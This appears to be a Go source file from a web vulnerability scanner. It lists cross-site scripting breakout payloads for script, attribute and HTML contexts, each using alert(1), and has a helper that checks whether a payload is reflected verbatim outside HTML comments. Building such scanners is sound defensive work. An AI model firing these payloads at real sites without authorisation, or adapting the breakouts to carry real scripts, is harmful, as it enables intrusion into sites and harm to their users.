package activescan

import "strings"

// xssBreakoutCandidates returns context-appropriate payloads for escalating a
// confirmed unescaped reflection into a working XSS PoC, ordered from most to
// least likely to execute in that context. They contain no destructive action:
// alert(1) only proves script execution.
func xssBreakoutCandidates(ctxKind string) []string {
	switch ctxKind {
	case "script":
		return []string{
			`';alert(1);//`,
			`</script><script>alert(1)</script>`,
			`\';alert(1);//`,
		}
	case "attribute":
		return []string{
			`"><svg onload=alert(1)>`,
			`'><svg onload=alert(1)>`,
			`" onmouseover="alert(1)`,
			`' onmouseover='alert(1)`,
		}
	default:
		return []string{
			`<svg onload=alert(1)>`,
			`<img src=x onerror=alert(1)>`,
			`<script>alert(1)</script>`,
		}
	}
}

// payloadSurvivedVerbatim reports whether candidate appears in body exactly as
// sent. Entity-encoded echoes (&lt;svg...) do not count: they cannot execute.
func payloadSurvivedVerbatim(body, candidate string) bool {
	if candidate == "" {
		return false
	}
	for offset := 0; ; {
		idx := strings.Index(body[offset:], candidate)
		if idx < 0 {
			return false
		}
		abs := offset + idx
		// Reject when the payload is inside an HTML comment: reflected but inert.
		before := body[:abs]
		open := strings.LastIndex(before, "<!--")
		closeAt := strings.LastIndex(before, "-->")
		if open <= closeAt {
			return true
		}
		offset = abs + len(candidate)
		if offset >= len(body) {
			return false
		}
	}
}
